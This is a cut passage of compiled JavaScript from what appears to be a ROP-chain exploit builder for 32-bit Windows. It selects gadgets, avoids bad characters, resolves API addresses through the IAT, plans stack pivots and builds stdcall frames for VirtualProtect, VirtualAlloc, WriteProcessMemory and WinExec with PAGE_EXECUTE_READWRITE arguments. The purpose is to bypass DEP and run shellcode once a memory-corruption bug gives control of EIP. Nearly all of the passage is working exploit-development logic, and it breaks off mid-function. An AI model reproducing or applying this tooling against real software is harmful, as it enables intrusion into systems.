    const preserve = new Set(((_b = options.preserve) != null ? _b : []).map((reg) => reg.toLowerCase()));
    const badchars = (_c = options.badchars) != null ? _c : [];
    const maxGadgets = (_d = options.maxGadgets) != null ? _d : 12;
    const unsatisfied = [];
    const notes = [];
    if (output !== "eax") return { state: "UNSATISFIED", strategy: candidate.strategy, steps: [], gadgetCount: 0, stackBytes: 0, clobbers: [], unsatisfied: ["Phase 2 currently supports EAX output only."], notes };
    if (!candidate.exportRvaVerified || !candidate.pointerResolved || !candidate.targetModuleVerified) {
      return { state: "UNSATISFIED", strategy: candidate.strategy, steps: [], gadgetCount: 0, stackBytes: 0, clobbers: [], unsatisfied: ["Phase 1 address evidence is incomplete; rebuild from a validated candidate."], notes };
    }
    if (options.continuation === void 0) unsatisfied.push("A concrete continuation address is required after the final RET.");
    if (options.continuation !== void 0 && !dwordIsByteSafe(BigInt(options.continuation), badchars)) unsatisfied.push("Continuation address contains a forbidden byte.");
    const popEax = pickPop(index, "eax", preserve, output);
    const loadEax = pickLoad(index, output, preserve);
    if (!popEax) unsatisfied.push("No exact `pop eax ; ret` gadget satisfies preservation constraints.");
    if (!loadEax) unsatisfied.push("No exact `mov eax, [eax] ; ret` gadget satisfies preservation constraints.");
    const operations = [];
    if (popEax && loadEax) {
      if (!candidate.slotPayloadSafe) unsatisfied.push("IAT slot contains a forbidden byte; dynamic slot-address construction is not implemented in this milestone.");
      else {
        operations.push({ gadget: popEax, operand: Number(candidate.slot), comment: `pop eax = IAT slot 0x${candidate.slot.toString(16).toUpperCase()}` });
        operations.push({ gadget: loadEax, comment: "mov eax, [eax] (live IAT target)" });
      }
    }
    if (candidate.strategy === "derived-address") {
      const components = candidate.anchor ? addends(candidate.anchor.delta, badchars) : void 0;
      if (!components) unsatisfied.push("No one- or two-addend byte-safe displacement decomposition was found.");
      const popEbp = pickPop(index, "ebp", preserve, output);
      const addEaxEbp = pickAdd(index, output, "ebp", preserve);
      if (!popEbp) unsatisfied.push("No exact `pop ebp ; ret` gadget satisfies preservation constraints.");
      if (!addEaxEbp) unsatisfied.push("No `add eax, ebp ; ... ; ret` gadget satisfies preservation constraints.");
      if (components && popEbp && addEaxEbp) {
        for (const component of components) {
          operations.push({ gadget: popEbp, operand: component, comment: `pop ebp = 0x${component.toString(16).toUpperCase().padStart(8, "0")}` });
          operations.push({ gadget: addEaxEbp, comment: "add eax, ebp" });
        }
        notes.push(`Displacement encoded as ${components.map((value) => `0x${value.toString(16).toUpperCase().padStart(8, "0")}`).join(" + ")}.`);
      }
    }
    if (operations.length > maxGadgets) unsatisfied.push(`Construction needs ${operations.length} gadgets; maxGadgets is ${maxGadgets}.`);
    for (const operation of operations) {
      const address = firstKnownAddress(operation.gadget);
      if (!dwordIsByteSafe(address, badchars)) unsatisfied.push(`Gadget address 0x${address.toString(16).toUpperCase()} contains a forbidden byte.`);
      if (retImmBytes(operation.gadget) % 4 !== 0) unsatisfied.push(`Gadget at 0x${address.toString(16).toUpperCase()} has ret ${retImmBytes(operation.gadget)}, which cannot be represented by DWORD stack padding.`);
      if (operation.operand !== void 0 && !dwordIsByteSafe(BigInt(operation.operand), badchars)) {
        unsatisfied.push(`Operand 0x${operation.operand.toString(16).toUpperCase()} contains a forbidden byte.`);
      }
    }
    if (unsatisfied.length > 0) return { state: "UNSATISFIED", strategy: candidate.strategy, steps: [], gadgetCount: operations.length, stackBytes: 0, clobbers: [], unsatisfied, notes };
    const steps = [];
    const clobbers = /* @__PURE__ */ new Set();
    let pendingPadding = 0;
    for (const operation of operations) {
      steps.push({ kind: "gadget", address: firstKnownAddress(operation.gadget), comment: operation.comment });
      for (let word = 0; word < pendingPadding; word += 1) steps.push({ kind: "value", value: 1094795585, comment: "ret immediate padding" });
      pendingPadding = retImmBytes(operation.gadget) / 4;
      if (operation.operand !== void 0) steps.push({ kind: "value", value: operation.operand, comment: operation.comment });
      for (const reg of writes(operation.gadget)) if (reg !== output) clobbers.add(reg);
    }
    steps.push({ kind: "value", value: options.continuation, comment: "required continuation after API resolution" });
    for (let word = 0; word < pendingPadding; word += 1) steps.push({ kind: "value", value: 1094795585, comment: "ret immediate padding" });
    return {
      state: "CHAIN_CONSTRUCTED",
      strategy: candidate.strategy,
      steps,
      gadgetCount: operations.length,
      stackBytes: steps.length * 4,
      clobbers: [...clobbers].sort(),
      expectedOutput: candidate.target.address,
      unsatisfied: [],
      notes
    };
  }
  function buildBestApiResolution(index, candidates2, options = {}) {
    var _a;
    const attempts = candidates2.map((candidate) => {
      if (!candidate.exportRvaVerified || !candidate.pointerResolved || !candidate.targetModuleVerified) {
        return { candidate, rejectionReasons: ["Phase 1 address evidence is incomplete."] };
      }
      const plan = buildApiResolution(index, candidate, options);
      return { candidate, plan, rejectionReasons: plan.state === "CHAIN_CONSTRUCTED" ? [] : plan.unsatisfied };
    });
    const successful = attempts.filter((attempt) => {
      var _a2;
      return ((_a2 = attempt.plan) == null ? void 0 : _a2.state) === "CHAIN_CONSTRUCTED";
    });
    successful.sort((left, right) => left.plan.gadgetCount - right.plan.gadgetCount || left.plan.stackBytes - right.plan.stackBytes || left.plan.clobbers.length - right.plan.clobbers.length);
    const selected = (_a = successful[0]) != null ? _a : attempts.find((attempt) => attempt.plan !== void 0);
    return selected ? { candidate: selected.candidate, plan: selected.plan, attempts } : { attempts };
  }

  // src/rop/api_select.ts
  var DEP_BYPASS_API_ARG_COUNTS = {
    VirtualProtect: 4,
    VirtualAlloc: 4,
    WriteProcessMemory: 5,
    VirtualProtectEx: 5,
    VirtualAllocEx: 5,
    WinExec: 2
  };
  function scoreApiCandidate(api, iatSlot, slotClean, argCount) {
    let score = 0;
    const reasons = [];
    if (iatSlot !== void 0) {
      score += 50;
      reasons.push("IAT slot found");
      if (slotClean) {
        score += 20;
        reasons.push("slot address badchar-free");
      } else {
        score -= 10;
        reasons.push("slot address contains badchar(s)");
      }
    } else {
      reasons.push("IAT slot NOT found");
    }
    score += Math.max(0, 10 - argCount * 2);
    reasons.push(argCount <= 4 ? `${argCount} args (compact frame)` : `${argCount} args`);
    if (api === "VirtualAlloc") {
      score += 5;
      reasons.push("preferred default");
    }
    if (api.endsWith("Ex")) {
      score -= 5;
      reasons.push("Ex variant (less common)");
    }
    return { api, iatSlot, slotFound: iatSlot !== void 0, slotClean, argCount, score, reasons };
  }
  function rankApiCandidates(apis, resolve, argCounts = DEP_BYPASS_API_ARG_COUNTS) {
    return apis.map((api) => {
      var _a;
      const { slot, slotClean } = resolve(api);
      return scoreApiCandidate(api, slot, slotClean, (_a = argCounts[api]) != null ? _a : 0);
    }).sort((a, b) => b.score - a.score);
  }

  // src/rop/planner.ts
  var STDCALL_ARG_COUNT = {
    VirtualProtect: 4,
    VirtualAlloc: 4,
    WriteProcessMemory: 5,
    VirtualProtectEx: 5,
    VirtualAllocEx: 5,
    WinExec: 2,
    LoadLibraryA: 1,
    GetProcAddress: 2
  };
  var STRATEGY_NAMES = /* @__PURE__ */ new Map([
    ["virtualprotect", "VirtualProtect"],
    ["virtualalloc", "VirtualAlloc"],
    ["writeprocessmemory", "WriteProcessMemory"],
    ["virtualprotectex", "VirtualProtectEx"],
    ["virtualallocex", "VirtualAllocEx"],
    ["winexec", "WinExec"],
    ["loadlibrarya", "LoadLibraryA"],
    ["loadlibrary", "LoadLibraryA"],
    ["getprocaddress", "GetProcAddress"],
    ["stackpivot", "Stack Pivot"],
    ["stack pivot", "Stack Pivot"]
  ]);
  function unique(values) {
    return [...new Set(values)];
  }
  function definitionsFor(strategy) {
    const apiName = strategy === "Stack Pivot" ? "continuation" : strategy;
    if (strategy === "Stack Pivot") {
      return [
        {
          shape: "STACK_PIVOT_FRAME",
          complexity: "LOW",
          required: ["STACK_PIVOT", "DISPATCH_RET"],
          assumptions: [],
          preconditions: [
            "A controlled, writable memory region can hold the continuation frame.",
            "The pivot source register or memory contains a valid pointer to the controlled region."
          ],
          iatExempt: true
        }
      ];
    }
    return [
      {
        shape: "SYNTHETIC_STDCALL_FRAME",
        complexity: "LOW",
        required: ["DISPATCH_RET"],
        assumptions: [],
        preconditions: [
          "EIP is controlled (e.g. via SEH overwrite or saved return address).",
          `ESP points to or can reach a region with ${(STDCALL_ARG_COUNT[strategy] + 2) * 4}+ contiguous controlled bytes.`,
          `${apiName} address is known or resolvable at exploit time.`,
          "All frame values are encodable under the current charset."
        ],
        iatExempt: true
      },
      {
        shape: "STACK_PIVOT_FRAME",
        complexity: "LOW",
        required: ["STACK_PIVOT", "DISPATCH_RET"],
        assumptions: [],
        preconditions: [
          "A controlled, writable memory region can hold the synthetic frame.",
          "The pivot source register or memory contains a valid pointer to the controlled region.",
          `${apiName} address is known or resolvable at exploit time.`
        ],
        iatExempt: true
      },
      {
        shape: "RET_DISPATCH",
        complexity: "LOW",
        required: ["DISPATCH_RET"],
        assumptions: [],
        preconditions: [
          "ESP points to a controlled region large enough for the stdcall frame.",
          `${apiName} address is encodable and placed at ESP when ret executes.`,
          "Stdcall arguments follow the API address on the stack."
        ],
        iatExempt: true
      },
      {
        shape: "PUSHAD_DISPATCH",
        complexity: "MEDIUM",
        required: ["LOAD_CONSTANT", "DISPATCH_PUSHAD"],
        assumptions: [],
        preconditions: [
          "Registers can be loaded with the required API arguments via pop gadgets.",
          `The PUSHAD stack layout matches the ${apiName} stdcall ABI.`,
          "ESP at pushad time points into the shellcode or NOP sled (used as lpAddress)."
        ]
      },
      {
        shape: "CALL_REGISTER",
        complexity: "HIGH",
        required: ["LOAD_CONSTANT", "DISPATCH_CALL_REGISTER"],
        assumptions: [],
        preconditions: [
          `The API address must be loaded into the dispatch register before call.`,
          `A valid stdcall frame for ${apiName} must exist at [ESP] when call executes (return addr is pushed by call).`,
          "The call target must not clobber registers or stack state needed by the API."
        ]
      },
      {
        shape: "JMP_REGISTER",
        complexity: "HIGH",
        required: ["LOAD_CONSTANT", "DISPATCH_JMP_REGISTER"],
        assumptions: [],
        preconditions: [
          `The API address must be loaded into the dispatch register before jmp.`,
          `ESP must point to: [RETURN_ADDR][arg1][arg2]... since jmp does not push a return address.`,
          `The full ${apiName} stdcall frame must already be on the stack.`
        ]
      }
    ];
  }
  function normalizeExploitStrategy(value) {
    return STRATEGY_NAMES.get(value.trim().toLowerCase());
  }
  function availableCapabilityKinds(index) {
    return unique(index.gadgets.flatMap((gadget) => gadget.capabilities.map((capability2) => capability2.kind))).sort();
  }
  function planExploitStrategy(index, request, planId = 1) {
    var _a;
    const apiResolution = (_a = request.apiResolution) != null ? _a : "direct";
    const available = availableCapabilityKinds(index);
    const availableSet = new Set(available);
    const definitions = definitionsFor(request.strategy);
    const strategies = definitions.map((definition, offset) => {
      const required = unique([
        ...definition.required,
        ...apiResolution === "iat" && !definition.iatExempt ? ["LOAD_MEMORY"] : []
      ]);
      const satisfied = required.filter((capability2) => availableSet.has(capability2));
      const missing = required.filter((capability2) => !availableSet.has(capability2));
      const hasPreconditions = definition.preconditions.length > 0;
      return {
        id: offset + 1,
        shape: definition.shape,
        possible: missing.length === 0,
        feasibility: missing.length === 0 && hasPreconditions ? "exploit-state-dependent" : missing.length === 0 ? "capability-feasible" : "exploit-state-dependent",
        recommended: false,
        complexity: definition.complexity,
        required,
        satisfied,
        missing,
        assumptions: definition.assumptions,
        preconditions: definition.preconditions,
        reason: missing.length === 0 ? "All required capabilities present. Exploit-state preconditions must be verified." : `Missing semantic capabilities: ${missing.join(", ")}.`
      };
    });
    const recommendation = strategies.find((strategy) => strategy.possible);
    if (recommendation) {
      recommendation.recommended = true;
    }
    return {
      id: planId,
      strategy: request.strategy,
      apiResolution,
      corpusCapabilities: available,
      strategies
    };
  }
  function strategyPlanRows(plan) {
    return plan.strategies.map((strategy) => ({
      Plan: plan.id.toString(),
      Strategy: plan.strategy,
      Shape: strategy.shape,
      Possible: strategy.possible ? "yes" : "no",
      Feasibility: strategy.possible ? strategy.feasibility : "",
      Recommended: strategy.recommended ? "yes" : "",
      Complexity: strategy.complexity,
      Required: strategy.required.join(", "),
      Satisfied: strategy.satisfied.join(", "),
      Missing: strategy.missing.join(", "),
      Preconditions: strategy.preconditions.join(" | "),
      Reason: strategy.reason
    }));
  }

  // src/rop/emitter.ts
  function knownAddress(gadget) {
    var _a;
    const location = gadget.locations.find((candidate) => candidate.virtualAddress !== void 0);
    return (location == null ? void 0 : location.virtualAddress) === void 0 ? void 0 : { address: BigInt(location.virtualAddress), module: (_a = location.module) != null ? _a : "unknown" };
  }
  function exactStackDelta(gadget) {
    const values = [...gadget.semanticSummary.summary.stackDelta.values.exact];
    return values.length === 1 ? values[0] : void 0;
  }
  function sideEffectCount(gadget) {
    const summary = gadget.semanticSummary.summary;
    return summary.writes.values.exact.size + summary.writes.values.conservative.size + summary.memoryReads.values.exact.size + summary.memoryReads.values.conservative.size + (summary.memoryWrites.values.exact.size + summary.memoryWrites.values.conservative.size) * 2;
  }
  function rankCandidates(gadgets) {
    return gadgets.filter((gadget) => knownAddress(gadget) !== void 0).sort((left, right) => {
      var _a, _b;
      const sideEffectDifference = sideEffectCount(left) - sideEffectCount(right);
      if (sideEffectDifference !== 0) return sideEffectDifference;
      const stackDifference = ((_a = exactStackDelta(left)) != null ? _a : Number.MAX_SAFE_INTEGER) - ((_b = exactStackDelta(right)) != null ? _b : Number.MAX_SAFE_INTEGER);
      if (stackDifference !== 0) return stackDifference;
      const lengthDifference = left.instructions.length - right.instructions.length;
      return lengthDifference !== 0 ? lengthDifference : right.score - left.score;
    });
  }
  var RankedSemanticEmitter = class {
    emit(index, plan, strategyId) {
      const strategy = strategyId === void 0 ? plan.strategies.find((candidate) => candidate.recommended) : plan.strategies.find((candidate) => candidate.id === strategyId);
      if (!strategy) {
        return {
          planId: plan.id,
          strategy: plan.strategy,
          strategyId: strategyId != null ? strategyId : 0,
          shape: "RET_DISPATCH",
          success: false,
          gadgets: [],
          missing: [],
          diagnostics: ["No matching or recommended strategy exists for this plan."]
        };
      }
      if (!strategy.possible) {
        return {
          planId: plan.id,
          strategy: plan.strategy,
          strategyId: strategy.id,
          shape: strategy.shape,
          success: false,
          gadgets: [],
          missing: strategy.missing,
          diagnostics: [strategy.reason]
        };
      }
      const gadgets = [];
      const missing = [];
      for (const capability2 of strategy.required) {
        const selected = rankCandidates(index.query({ capability: capability2 }))[0];
        const location = selected ? knownAddress(selected) : void 0;
        if (!selected || !location) {
          missing.push(capability2);
          continue;
        }
        gadgets.push({
          capability: capability2,
          canonicalId: selected.canonicalId,
          address: location.address,
          module: location.module,
          sequence: selected.instructions.map((instruction) => instruction.normalizedText).join(" ; "),
          score: selected.score,
          stackDelta: exactStackDelta(selected),
          sideEffects: sideEffectCount(selected)
        });
      }
      return {
        planId: plan.id,
        strategy: plan.strategy,
        strategyId: strategy.id,
        shape: strategy.shape,
        success: missing.length === 0,
        gadgets,
        missing,
        diagnostics: missing.length === 0 ? ["Gadget assignment (not an ordered executable chain). Use chain_vp/chain_wpm/chain_va for executable chain output."] : [`No address-bearing gadget satisfies: ${missing.join(", ")}.`]
      };
    }
  };
  function emissionRows(result3) {
    if (result3.gadgets.length === 0) {
      return [{
        Plan: result3.planId.toString(),
        Strategy: `${result3.strategy} / ${result3.shape}`,
        Status: result3.success ? "ok" : "unavailable",
        Missing: result3.missing.join(", "),
        Diagnostic: result3.diagnostics.join(" ")
      }];
    }
    return result3.gadgets.map((gadget) => {
      var _a, _b;
      return {
        Plan: result3.planId.toString(),
        Strategy: `${result3.strategy} / ${result3.shape}`,
        Capability: gadget.capability,
        Address: `0x${gadget.address.toString(16).toUpperCase()}`,
        Module: gadget.module,
        Sequence: gadget.sequence,
        Score: gadget.score.toString(),
        StackDelta: (_b = (_a = gadget.stackDelta) == null ? void 0 : _a.toString()) != null ? _b : "unknown",
        SideEffects: gadget.sideEffects.toString()
      };
    });
  }

  // src/rop/synthesizer.ts
  function hex322(value) {
    const v = typeof value === "bigint" ? value : BigInt(value >>> 0);
    return `0x${v.toString(16).toUpperCase().padStart(8, "0")}`;
  }
  function hexWidth(value, pointerSize) {
    if (pointerSize === 4) return hex322(value);
    const v = typeof value === "bigint" ? BigInt.asUintN(64, value) : BigInt.asUintN(64, BigInt(Math.trunc(value)));
    return `0x${v.toString(16).toUpperCase().padStart(16, "0")}`;
  }
  function uniqueBytes3(values) {
    const seen = /* @__PURE__ */ new Set();
    for (const v of values != null ? values : []) {
      if (Number.isInteger(v) && v >= 0 && v <= 255) seen.add(v & 255);
    }
    return [...seen].sort((a, b) => a - b);
  }
  function badcharHits2(value, badchars) {
    if (badchars.length === 0) return [];
    const bad = new Set(badchars);
    const hits = [];
    const word = value >>> 0;
    for (let i = 0; i < 4; i++) {
      const byte = word >>> i * 8 & 255;
      if (bad.has(byte) && !hits.includes(byte)) hits.push(byte);
    }
    return hits;
  }
  function byteList2(bytes) {
    return bytes.map((b) => `0x${b.toString(16).toUpperCase().padStart(2, "0")}`).join(", ");
  }
  function badcharHitsWidth(value, badchars, pointerSize) {
    if (badchars.length === 0) return [];
    const bad = new Set(badchars);
    const v = typeof value === "bigint" ? BigInt.asUintN(64, value) : BigInt.asUintN(64, BigInt(Math.trunc(value)));
    const mask = BigInt(255);
    const hits = [];
    for (let i = 0; i < pointerSize; i++) {
      const byte = Number(v >> BigInt(8 * i) & mask);
      if (bad.has(byte) && !hits.includes(byte)) hits.push(byte);
    }
    return hits;
  }
  function gadgetSequence(gadget) {
    return gadget.instructions.map((i) => i.normalizedText).join(" ; ");
  }
  var GP_REGISTERS = ["eax", "ebx", "ecx", "edx", "esi", "edi", "ebp", "esp"];
  function findRetGadget(index) {
    return index.gadgets.filter((g) => g.instructions.length === 1 && g.instructions[0].mnemonic === "ret" && g.instructions[0].operands.length === 0 && firstKnownAddress(g) !== void 0).sort((a, b) => b.score - a.score)[0];
  }
  function classifyPivotSource(gadget) {
    const instrs = gadget.instructions;
    const first = instrs[0];
    if (first.mnemonic === "xchg" && first.operands.length === 2) {
      const ops = first.operands.map((o) => o.trim().toLowerCase());
      const espIdx = ops.indexOf("esp");
      if (espIdx >= 0) {
        const other = ops[1 - espIdx];
        return { source: "register", sourceRegister: other, clobbers: [other, "esp"] };
      }
    }
    if (first.mnemonic === "mov" && first.operands.length === 2) {
      const dst = first.operands[0].trim().toLowerCase();
      const src = first.operands[1].trim().toLowerCase();
      if (dst === "esp" && GP_REGISTERS.includes(src)) {
        return { source: "register", sourceRegister: src, clobbers: ["esp"] };
      }
    }
    if (first.mnemonic === "add" && first.operands.length === 2) {
      const dst = first.operands[0].trim().toLowerCase();
      if (dst === "esp") {
        const imm = first.operands[1].trim();
        const val = imm.startsWith("0x") ? parseInt(imm, 16) : parseInt(imm, 10);
        if (Number.isFinite(val)) {
          return { source: "esp-adjust", adjustment: val, clobbers: ["esp"] };
        }
      }
    }
    if (first.mnemonic === "sub" && first.operands.length === 2) {
      const dst = first.operands[0].trim().toLowerCase();
      if (dst === "esp") {
        const imm = first.operands[1].trim();
        const val = imm.startsWith("0x") ? parseInt(imm, 16) : parseInt(imm, 10);
        if (Number.isFinite(val)) {
          return { source: "esp-adjust", adjustment: -val, clobbers: ["esp"] };
        }
      }
    }
    return { source: "memory", clobbers: ["esp"] };
  }
  function selectPivotGadget(index, state) {
    const candidates2 = index.gadgets.filter((g) => g.capabilities.some((c) => c.kind === "STACK_PIVOT") && firstKnownAddress(g) !== void 0).sort((a, b) => {
      const aLen = a.instructions.length;
      const bLen = b.instructions.length;
      if (aLen !== bLen) return aLen - bLen;
      return b.score - a.score;
    });
    for (const gadget of candidates2) {
      const addr = firstKnownAddress(gadget);
      const { source, sourceRegister, adjustment, clobbers } = classifyPivotSource(gadget);
      if (source === "register" && sourceRegister) {
        const regState = state.registers[sourceRegister];
        if (!regState || regState.kind === "unknown") continue;
      }
      const stackDelta = gadget.semanticSummary.summary.stackDelta.values.exact;
      const delta = stackDelta.size === 1 ? [...stackDelta][0] : 0;
      return {
        gadget,
        semantics: {
          sequence: gadgetSequence(gadget),
          address: addr,
          source,
          sourceRegister,
          adjustment,
          stackDeltaBeforePivot: delta,
          clobbers
        }
      };
    }
    return void 0;
  }
  function validateForDirectApi(state, plan) {
    var _a;
    const blockers = [];
    const warnings = [];
    if (!state.control.instructionPointerControlled) {
      blockers.push({ kind: "blocker", source: "control", message: "EIP is not controlled." });
    }
    if (state.control.mechanism !== "saved-ret") {
      blockers.push({ kind: "blocker", source: "control", message: `Control mechanism "${state.control.mechanism}" is not saved-ret; DIRECT_API requires ret-based control transfer.` });
    }
    const frameSize = (apiFrameSlots(plan.strategy).length - 1) * 4;
    if (state.stack.controlledAfterEsp < frameSize) {
      blockers.push({ kind: "blocker", source: "stack", message: `Only ${state.stack.controlledAfterEsp} bytes controlled after ESP; ${frameSize} needed for ${plan.strategy} arguments (API address is the saved return, not on the stack).` });
    }
    if (!state.stack.writable) {
      blockers.push({ kind: "blocker", source: "stack", message: "Stack region after ESP is not writable." });
    }
    if (state.stack.executable) {
      warnings.push({ kind: "warning", source: "stack", message: "Stack is already executable; DEP bypass may be unnecessary." });
    }
    const alignment = (_a = state.stack.alignment) != null ? _a : 4;
    if (alignment % 4 !== 0) {
      warnings.push({ kind: "warning", source: "stack", message: `Stack alignment is ${alignment}-byte; stdcall frames assume 4-byte alignment.` });
    }
    if (plan.apiResolution === "iat" && state.constraints.apiResolution === "direct") {
      blockers.push({ kind: "blocker", source: "resolution", message: "Plan requires IAT resolution but exploit state constrains to direct resolution." });
    }
    if (plan.apiResolution === "direct" && state.constraints.apiResolution === "iat") {
      blockers.push({ kind: "blocker", source: "resolution", message: "Plan requires direct resolution but exploit state constrains to IAT resolution." });
    }
    return {
      viable: blockers.length === 0,
      entryPath: blockers.length === 0 ? "DIRECT_API" : void 0,
      blockers,
      warnings
    };
  }
  function validateForRetToFrame(state, plan, index) {
    var _a;
    const blockers = [];
    const warnings = [];
    if (!state.control.instructionPointerControlled) {
      blockers.push({ kind: "blocker", source: "control", message: "EIP is not controlled." });
    }
    if (state.control.mechanism !== "saved-ret") {
      blockers.push({ kind: "blocker", source: "control", message: `Control mechanism "${state.control.mechanism}" is not saved-ret; RET_TO_FRAME requires ret-based control transfer.` });
    }
    const strategy = plan.strategies.find(
      (s) => s.shape === "SYNTHETIC_STDCALL_FRAME" || s.shape === "RET_DISPATCH"
    );
    if (!(strategy == null ? void 0 : strategy.possible)) {
      blockers.push({ kind: "blocker", source: "plan", message: "No flat stdcall shape is capability-feasible in the current plan." });
    }
    if (!findRetGadget(index)) {
      blockers.push({ kind: "blocker", source: "corpus", message: "No plain ret gadget with a known address exists in the corpus." });
    }
    const frameSize = apiFrameSlots(plan.strategy).length * 4;
    if (state.stack.controlledAfterEsp < frameSize) {
      blockers.push({ kind: "blocker", source: "stack", message: `Only ${state.stack.controlledAfterEsp} bytes controlled after ESP; ${frameSize} needed for the ${plan.strategy} stdcall frame (ret gadget + API + args).` });
    }
    if (!state.stack.writable) {
      blockers.push({ kind: "blocker", source: "stack", message: "Stack region after ESP is not writable." });
    }
    if (state.stack.executable) {
      warnings.push({ kind: "warning", source: "stack", message: "Stack is already executable; DEP bypass may be unnecessary." });
    }
    if (plan.apiResolution === "iat" && state.constraints.apiResolution === "direct") {
      blockers.push({ kind: "blocker", source: "resolution", message: "Plan requires IAT resolution but exploit state constrains to direct resolution." });
    }
    if (plan.apiResolution === "direct" && state.constraints.apiResolution === "iat") {
      blockers.push({ kind: "blocker", source: "resolution", message: "Plan requires direct resolution but exploit state constrains to IAT resolution." });
    }
    const alignment = (_a = state.stack.alignment) != null ? _a : 4;
    if (alignment % 4 !== 0) {
      warnings.push({ kind: "warning", source: "stack", message: `Stack alignment is ${alignment}-byte; stdcall frames assume 4-byte alignment.` });
    }
    return {
      viable: blockers.length === 0,
      entryPath: blockers.length === 0 ? "RET_TO_FRAME" : void 0,
      blockers,
      warnings
    };
  }
  function validateForPivotToFrame(state, plan, index) {
    var _a;
    const blockers = [];
    const warnings = [];
    if (!state.control.instructionPointerControlled) {
      blockers.push({ kind: "blocker", source: "control", message: "EIP is not controlled." });
    }
    const pivotShape = plan.strategies.find((s) => s.shape === "STACK_PIVOT_FRAME");
    if (!(pivotShape == null ? void 0 : pivotShape.possible)) {
      blockers.push({ kind: "blocker", source: "plan", message: "STACK_PIVOT_FRAME is not capability-feasible in the current plan." });
    }
    const pivotSelection = selectPivotGadget(index, state);
    if (!pivotSelection) {
      const hasPivotGadgets = index.gadgets.some((g) => g.capabilities.some((c) => c.kind === "STACK_PIVOT") && firstKnownAddress(g) !== void 0);
      if (hasPivotGadgets) {
        blockers.push({ kind: "blocker", source: "pivot", message: "Pivot gadgets exist but none have a source register in a known state. Declare the register state in ExploitState.registers." });
      } else {
        blockers.push({ kind: "blocker", source: "corpus", message: "No stack-pivot gadget with a known address exists in the corpus." });
      }
    }
    const hasControlledRegion = ((_a = state.memory) != null ? _a : []).some(
      (r) => r.controlled && r.writable && r.size >= 24
    );
    if (!hasControlledRegion && state.stack.controlledAfterEsp < 24) {
      blockers.push({ kind: "blocker", source: "memory", message: "No controlled, writable memory region large enough for a stdcall frame is described in the exploit state." });
    }
    if (state.stack.controlledAfterEsp < 8) {
      blockers.push({ kind: "blocker", source: "stack", message: "Fewer than 8 controlled bytes after ESP; not enough room for a pivot gadget address and target." });
    }
    if (plan.apiResolution === "iat" && state.constraints.apiResolution === "direct") {
      blockers.push({ kind: "blocker", source: "resolution", message: "Plan requires IAT resolution but exploit state constrains to direct resolution." });
    }
    if (plan.apiResolution === "direct" && state.constraints.apiResolution === "iat") {
      blockers.push({ kind: "blocker", source: "resolution", message: "Plan requires direct resolution but exploit state constrains to IAT resolution." });
    }
    return {
      viable: blockers.length === 0,
      entryPath: blockers.length === 0 ? "PIVOT_TO_FRAME" : void 0,
      blockers,
      warnings
    };
  }
  function apiFrameSlots(strategy) {
    switch (strategy) {
      case "VirtualProtect":
        return [
          { role: "api-address", placeholder: "VIRTUALPROTECT", comment: "VirtualProtect" },
          { role: "return-address", placeholder: "RETURN_ADDR", comment: "return address (e.g. shellcode or jmp esp)" },
          { role: "arg1-lpAddress", placeholder: "LP_ADDRESS", comment: "lpAddress" },
          { role: "arg2-dwSize", value: 513, comment: "dwSize" },
          { role: "arg3-flNewProtect", value: 64, comment: "flNewProtect = PAGE_EXECUTE_READWRITE" },
          { role: "arg4-lpflOldProtect", placeholder: "WRITABLE", comment: "lpflOldProtect (writable dummy)" }
        ];
      case "VirtualAlloc":
        return [
          { role: "api-address", placeholder: "VIRTUALALLOC", comment: "VirtualAlloc" },
          { role: "return-address", placeholder: "RETURN_ADDR", comment: "return address" },
          { role: "arg1-lpAddress", placeholder: "LP_ADDRESS", comment: "lpAddress" },
          { role: "arg2-dwSize", value: 513, comment: "dwSize" },
          { role: "arg3-flAllocationType", value: 4096, comment: "flAllocationType = MEM_COMMIT" },
          { role: "arg4-flProtect", value: 64, comment: "flProtect = PAGE_EXECUTE_READWRITE" }
        ];
      case "WriteProcessMemory":
        return [
          { role: "api-address", placeholder: "WRITEPROCESSMEMORY", comment: "WriteProcessMemory" },
          { role: "return-address", placeholder: "RETURN_ADDR", comment: "return address" },
          { role: "arg1-hProcess", value: 4294967295, comment: "hProcess = GetCurrentProcess()" },
          { role: "arg2-lpBaseAddress", placeholder: "LP_BASE_ADDRESS", comment: "lpBaseAddress (executable dest)" },
          { role: "arg3-lpBuffer", placeholder: "LP_BUFFER", comment: "lpBuffer (source shellcode)" },
          { role: "arg4-nSize", placeholder: "NSIZE", comment: "nSize" },
          { role: "arg5-lpNBW", placeholder: "WRITABLE", comment: "lpNumberOfBytesWritten (writable dummy)" }
        ];
      case "VirtualProtectEx":
        return [
          { role: "api-address", placeholder: "VIRTUALPROTECTEX", comment: "VirtualProtectEx" },
          { role: "return-address", placeholder: "RETURN_ADDR", comment: "return address (e.g. shellcode or jmp esp)" },
          { role: "arg1-hProcess", value: 4294967295, comment: "hProcess = GetCurrentProcess()" },
          { role: "arg2-lpAddress", placeholder: "LP_ADDRESS", comment: "lpAddress" },
          { role: "arg3-dwSize", value: 513, comment: "dwSize" },
          { role: "arg4-flNewProtect", value: 64, comment: "flNewProtect = PAGE_EXECUTE_READWRITE" },
          { role: "arg5-lpflOldProtect", placeholder: "WRITABLE", comment: "lpflOldProtect (writable dummy)" }
        ];
      case "VirtualAllocEx":
        return [
          { role: "api-address", placeholder: "VIRTUALALLOCEX", comment: "VirtualAllocEx" },
          { role: "return-address", placeholder: "RETURN_ADDR", comment: "return address" },
          { role: "arg1-hProcess", value: 4294967295, comment: "hProcess = GetCurrentProcess()" },
          { role: "arg2-lpAddress", placeholder: "LP_ADDRESS", comment: "lpAddress" },
          { role: "arg3-dwSize", value: 513, comment: "dwSize" },
          { role: "arg4-flAllocationType", value: 4096, comment: "flAllocationType = MEM_COMMIT" },
          { role: "arg5-flProtect", value: 64, comment: "flProtect = PAGE_EXECUTE_READWRITE" }
        ];
      case "WinExec":
        return [
          { role: "api-address", placeholder: "WINEXEC", comment: "WinExec" },
          { role: "return-address", placeholder: "RETURN_ADDR", comment: "return address (e.g. ExitProcess or a ret)" },
          { role: "arg1-lpCmdLine", placeholder: "LP_CMDLINE", comment: "lpCmdLine (pointer to command string)" },
          { role: "arg2-uCmdShow", value: 1, comment: "uCmdShow = SW_SHOWNORMAL" }
        ];
      case "LoadLibraryA":
        return [
          { role: "api-address", placeholder: "LOADLIBRARYA", comment: "LoadLibraryA" },
          { role: "return-address", placeholder: "RETURN_ADDR", comment: "return address (e.g. next stage or GetProcAddress chain)" },
          { role: "arg1-lpLibFileName", placeholder: "LP_LIBFILENAME", comment: "lpLibFileName (pointer to DLL name string)" }
        ];
      case "GetProcAddress":
        return [
